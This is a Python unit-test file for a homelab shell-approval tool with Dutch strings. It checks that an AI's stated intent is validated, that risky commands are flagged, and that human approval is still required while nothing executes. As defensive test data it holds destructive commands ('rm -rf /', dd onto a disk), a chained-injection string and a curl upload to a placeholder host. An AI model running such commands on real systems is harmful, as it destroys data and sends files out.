"""Synthetic, inert checks for the shell review basis. Nothing is executed."""
import json
import os
from pathlib import Path
from tempfile import TemporaryDirectory
import unittest
import uuid
from unittest.mock import patch

import action_intent as ai
import core
import routine_ops

READ_ONLY = {"purpose": "Vrije schijfruimte van /data controleren.", "scope": "node-a, alleen /data",
             "reads": "Bestandssysteemstatistieken", "writes": "Niets", "external_destination": "geen",
             "expected_impact": "read_only", "reversibility": "reversible",
             "risk_reason": "Leest alleen statistieken; root nodig voor de mount."}


class LedgerCase(unittest.TestCase):
    def setUp(self):
        sandbox = self.enterContext(TemporaryDirectory())
        self.enterContext(patch.object(core, "DATA", Path(sandbox)))
        # Password-sudo hosts refuse elevated preparation without their runtime secret.
        self.enterContext(patch.dict(os.environ, {"SUDO_PASSWORD_NODE_A": "test-secret",
                                                  "SUDO_PASSWORD_PAAS_1": "test-secret"}))
        # Any remote call in these tests would be a failure: nothing may execute.
        self.run_guard = self.enterContext(patch.object(core, "_run", side_effect=AssertionError("must not execute")))

    def rows(self):
        with core.transaction() as db:
            return db.execute("SELECT id,action,state FROM actions").fetchall()


class ValidateTests(unittest.TestCase):
    def test_accepts_bounded_expectation_and_hex_digests(self):
        value = ai.validate({**READ_ONLY, "data": "Archief met SHA-256 " + "ab" * 32})
        self.assertEqual(value["expected_impact"], "read_only")
        self.assertIsNone(ai.validate(None))

    def test_rejects_secrets_unknown_fields_and_bad_values(self):
        bad = [
            {"purpose": "x", "approve": True},
            {"purpose": "Inloggen met password=hunter2"},
            {"purpose": "Sleutel -----BEGIN OPENSSH PRIVATE KEY----- abc"},
            {"purpose": "Gebruik ghp_" + "a" * 30},
            {"purpose": "Gebruik token: abc"},
            {"purpose": "Blob " + "Q" * 30 + "+/" + "z" * 30},
            {"purpose": "ctrl\x1b[31m"},
            {"purpose": "x" * 301},
            {"purpose": "x", "expected_impact": "safe"},
            {"purpose": "x", "reversibility": "maybe"},
            {"scope": "zonder doel"},
            {},
            "read_only",
        ]
        for value in bad:
            with self.subTest(value=str(value)[:40]):
                with self.assertRaises(ValueError) as caught:
                    ai.validate(value)
                self.assertNotIn("hunter2", str(caught.exception))


class FixedDiagnosticTests(unittest.TestCase):
    def test_only_exact_fixed_commands_on_supported_hosts(self):
        self.assertEqual(ai.fixed_diagnostic("node-a", "df -h", True),
                         {"tool": "diagnostic_exec", "host": "node-a", "command": "df -h", "elevate": True})
        self.assertEqual(ai.fixed_diagnostic("node-a", "  id\n", False)["command"], "id")
        for host, script, elevate in (("node-a", "df -h /data", True), ("node-a", "df -h; rm -rf /", True),
                                      ("node-a", "df  -h", True), ("node-a", "sudo df -h", False),
                                      ("node-a", "df -h\nid", False), ("unknown", "id", False),
                                      ("qnap", "df -h", False), ("qnap", "id", True), ("qnap", "docker ps", False)):
            with self.subTest(script=script, host=host):
                self.assertIsNone(ai.fixed_diagnostic(host, script, elevate))
        self.assertEqual(ai.fixed_diagnostic("qnap", "id", False)["command"], "id")

    def test_refusal_creates_nothing_and_workflows_keep_their_ledger_step(self):
        with self.assertRaisesRegex(ValueError, r'diagnostic_exec\(host="node-a", command="df -h", elevate=true\)'):
            ai.refuse_fixed_diagnostic("node-a", "df -h", True)
        self.assertIsNone(ai.refuse_fixed_diagnostic("node-a", "df -h", True, "wf", "step"))
        with self.assertRaisesRegex(ValueError, "readonly_exec_command"):
            ai.refuse_fixed_diagnostic("node-a", "df -h /data", True)


class SignalTests(unittest.TestCase):
    def test_signals_only_escalate(self):
        cases = {
            "rm -rf ~/exports": ["verwijderen"],
            "dd if=/dev/zero of=/dev/sdb": ["schrijven", "overschrijven of formatteren"],
            "echo x > /etc/motd": ["schrijven"],
            "du -sh /var 2>&1 >/dev/null": [],
            "df -h /data": [],
            "curl -s https://example.invalid": ["netwerk naar buiten"],
            "eval \"$(cat x)\"": ["dynamische of ingebedde code"],
            "docker volume prune -f": ["service of container wijzigen"],
        }
        for script, expected in cases.items():
            with self.subTest(script=script):
                self.assertEqual(ai.signals(script), expected)


    def test_write_signal_patterns(self):
        # DEF-02 (0.12.4): every common write gives "schrijven"; rm stays "verwijderen".
        writes = ["touch /tmp/homelab-mcp-test", "echo a > /tmp/f", "echo a >> /tmp/f", "cmd 2>/tmp/err",
                  "ls | tee /tmp/out", "mkdir -p /srv/x", "cp a b", "mv a b", "sed -i s/a/b/ f", "sed -E -i s/a/b/ f",
                  "truncate -s 0 f", "chmod 600 f", "chown app f", "ln -s a b", "dd if=/dev/zero of=/tmp/img bs=1M count=1"]
        for script in writes:
            with self.subTest(script=script):
                self.assertIn("schrijven", ai.signals(script))
        for script in ["ls >/dev/null 2>&1", "ls &>/dev/null", "cmd 2>&1", "echo hi >&2", "echo x >>/dev/null",
                       "echo x > /dev/stderr", "sed -n p f", "cat f | grep x", "[ 1 -gt 0 ]", "df -h"]:
            with self.subTest(script=script):
                self.assertNotIn("schrijven", ai.signals(script))
        self.assertEqual(ai.signals("rm -f /tmp/homelab-mcp-test"), ["verwijderen"])

    def test_write_signal_conflicts_only_with_read_only_expectation(self):
        read_only = ai.shell_basis("node-a", "touch /tmp/x", False, {"purpose": "Kijken", "expected_impact": "read_only"})
        self.assertEqual(read_only["facts"]["signals"], ["schrijven"])
        self.assertEqual(read_only["conflicts"], ["AI verwacht alleen-lezen, maar de opdracht bevat signalen voor: schrijven"])
        routine = ai.shell_basis("node-a", "touch /tmp/x", False, {"purpose": "Test", "expected_impact": "routine_write"})
        self.assertEqual(routine["conflicts"], [])
        no_ai = ai.shell_basis("node-a", "touch /tmp/x", False, None)
        self.assertEqual(no_ai["conflicts"], [])


class BasisTests(LedgerCase):
    def test_elevated_read_only_task_keeps_card_and_shows_ai_as_unverified(self):
        action = core.prepare_shell("node-a", "df -h /data", True, intent=READ_ONLY)
        basis = ai.shell_basis(action["host"], action["script"], action["elevated"], ai.load(action["id"]))
        self.assertEqual(basis["facts"]["privilege"], {"label": "sudo/root", "elevated": True})
        self.assertEqual(basis["facts"]["operational_impact"], "niet_vastgesteld")
        self.assertEqual(basis["facts"]["signals"], [])
        self.assertEqual(basis["ai_expectation"]["source"], "ai")
        self.assertIs(basis["ai_expectation"]["verified"], False)
        self.assertEqual(basis["conflicts"], [])
        self.assertIs(basis["approval"]["required"], True)
        # Existing backend risk and mandatory approval path unchanged.
        self.assertEqual(core.risk_for(action), "high / arbitrary shell")
        self.assertEqual(self.rows(), [(action["id"], "shell", "pending")])
        self.assertFalse(core.worker_once())

    def test_non_root_destructive_command_is_flagged_and_not_executed(self):
        intent = {"purpose": "Oude exportmap verwijderen.", "data": "~/exports", "writes": "Verwijdert ~/exports",
                  "expected_impact": "destructive", "reversibility": "irreversible"}
        action = core.prepare_shell("node-a", "rm -rf ~/exports", False, intent=intent)
        basis = ai.shell_basis("node-a", "rm -rf ~/exports", False, ai.load(action["id"]))
        self.assertEqual(basis["facts"]["privilege"]["label"], "Gewone SSH-gebruiker")
        self.assertEqual(basis["facts"]["signals"], ["verwijderen"])
        self.assertEqual(core.risk_for(action), "high / arbitrary shell")
        self.assertFalse(core.worker_once())
        self.run_guard.assert_not_called()

    def test_ai_read_only_claim_conflicts_with_signals_and_cannot_lower_anything(self):
        claim = {"purpose": "Alleen kijken.", "expected_impact": "read_only", "external_destination": "geen"}
        basis = ai.shell_basis("node-a", "rm -rf /srv/data; curl -T x https://example.invalid", True, claim)
        self.assertEqual(len(basis["conflicts"]), 2)
        self.assertEqual(basis["facts"]["operational_impact"], "niet_vastgesteld")
        self.assertIs(basis["approval"]["required"], True)

    def test_unknown_scope_without_intent_stays_uncertain(self):
        action = core.prepare_shell("node-a", 'bash ./deploy.sh "$TARGET"')
        basis = ai.shell_basis("node-a", action["script"], False, ai.load(action["id"]))
        self.assertIsNone(basis["ai_expectation"])
        self.assertIn("dynamische of ingebedde code", basis["facts"]["signals"])
        self.assertEqual(basis["facts"]["operational_impact"], "niet_vastgesteld")

    def test_rejected_intent_creates_no_action_and_stores_no_secret(self):
        with self.assertRaises(ValueError):
            core.prepare_shell("node-a", "id -u", intent={"purpose": "login met password=hunter2"})
        self.assertEqual(self.rows(), [])
        with core.transaction() as db:
            tables = {r[0] for r in db.execute("SELECT name FROM sqlite_master")}
            if "action_intent_v1" in tables:
                self.assertNotIn("hunter2", json.dumps(db.execute("SELECT * FROM action_intent_v1").fetchall()))

    def test_existing_mandatory_approval_path_is_unchanged(self):
        action = core.prepare_shell("node-a", "du -sh /var/lib/docker", True, intent=READ_ONLY)
        nonce = core.issue_card(action)
        reopened = core.pending_approval(action["id"])
        self.assertEqual(reopened["script"], action["script"])
        self.assertEqual(ai.load(action["id"])["purpose"], READ_ONLY["purpose"])
        core.ui_decide(action["id"], nonce, "reject")
        self.assertEqual(core.status(action["id"])["state"], "rejected")
        self.assertFalse(core.worker_once())
        self.run_guard.assert_not_called()

    def test_renewal_carries_the_same_explanation(self):
        action = core.prepare_shell("node-a", "du -sh /srv", intent=READ_ONLY)
        with core.transaction() as db:
            ai.copy(db, action["id"], "successor")
        self.assertEqual(ai.load("successor"), ai.load(action["id"]))


class RoutineMappingTests(LedgerCase):
    def policy(self, tmp):
        return json.dumps([{"id": "lab-volumes", "host": "node-a", "volumes": ["app-data"],
                            "root": tmp + "/backups", "timeout": 60, "queue_seconds": 300}])

    def test_bounded_routine_backup_uses_owner_policy_without_card(self):
        with patch.dict(os.environ, {routine_ops.ENV: self.policy("/srv")}):
            queued = routine_ops.request_backup("node-a", "app-data", str(uuid.uuid4()))
            self.assertEqual(queued["state"], "queued")
            self.assertEqual(queued["authorization"]["mode"], "owner_policy")
            with core.transaction() as db:
                tables = {r[0] for r in db.execute("SELECT name FROM sqlite_master")}
                tokens = db.execute("SELECT COUNT(*) FROM approval_tokens").fetchone()[0] if "approval_tokens" in tables else 0
            self.assertEqual(tokens, 0)
            # Outside the exact policy scope there is no delegation and no new grant.
            with self.assertRaisesRegex(ValueError, "No matching owner policy"):
                routine_ops.request_backup("node-a", "other-volume", str(uuid.uuid4()))
        # A free-shell backup of the same volume is not mapped: it keeps its card.
        action = core.prepare_shell("node-a", "tar czf /srv/backups/x.tgz -C /var/lib/docker/volumes/app-data .", True,
                                    intent={"purpose": "Back-up van app-data", "expected_impact": "routine_write"})
        self.assertEqual(core.risk_for(action), "high / arbitrary shell")
        self.assertIn("schrijven", ai.signals(action["script"]))
        self.run_guard.assert_not_called()



class IdenticalPendingTests(LedgerCase):
    def test_identical_open_cards_are_listed_not_merged(self):
        # DEF-03 (0.12.4): two clients preparing the same script get two cards; each shows the other.
        first = core.prepare_shell("node-a", "touch /tmp/homelab-mcp-test", False)
        second = core.prepare_shell("node-a", "touch /tmp/homelab-mcp-test", False)
        self.assertEqual(core.identical_pending_shell(second["id"], "node-a", second["script"], False), [first["id"]])
        self.assertEqual(core.identical_pending_shell(first["id"], "node-a", first["script"], False), [second["id"]])
        self.assertEqual(len([r for r in self.rows() if r[2] == "pending"]), 2)
        # Different privileges, host or script are not identical.
        self.assertEqual(core.identical_pending_shell(second["id"], "node-a", second["script"], True), [])
        self.assertEqual(core.identical_pending_shell(second["id"], "paas-1", second["script"], False), [])
        self.assertEqual(core.identical_pending_shell(second["id"], "node-a", "touch /tmp/other", False), [])
        # A decided or expired card no longer counts.
        with core.transaction() as db:
            db.execute("UPDATE actions SET state='rejected' WHERE id=?", (first["id"],))
        self.assertEqual(core.identical_pending_shell(second["id"], "node-a", second["script"], False), [])
        third = core.prepare_shell("node-a", "touch /tmp/homelab-mcp-test", False)
        with core.transaction() as db:
            db.execute("UPDATE actions SET expires=1 WHERE id=?", (third["id"],))
        self.assertEqual(core.identical_pending_shell(second["id"], "node-a", second["script"], False), [])
        self.run_guard.assert_not_called()


if __name__ == "__main__":
    unittest.main()
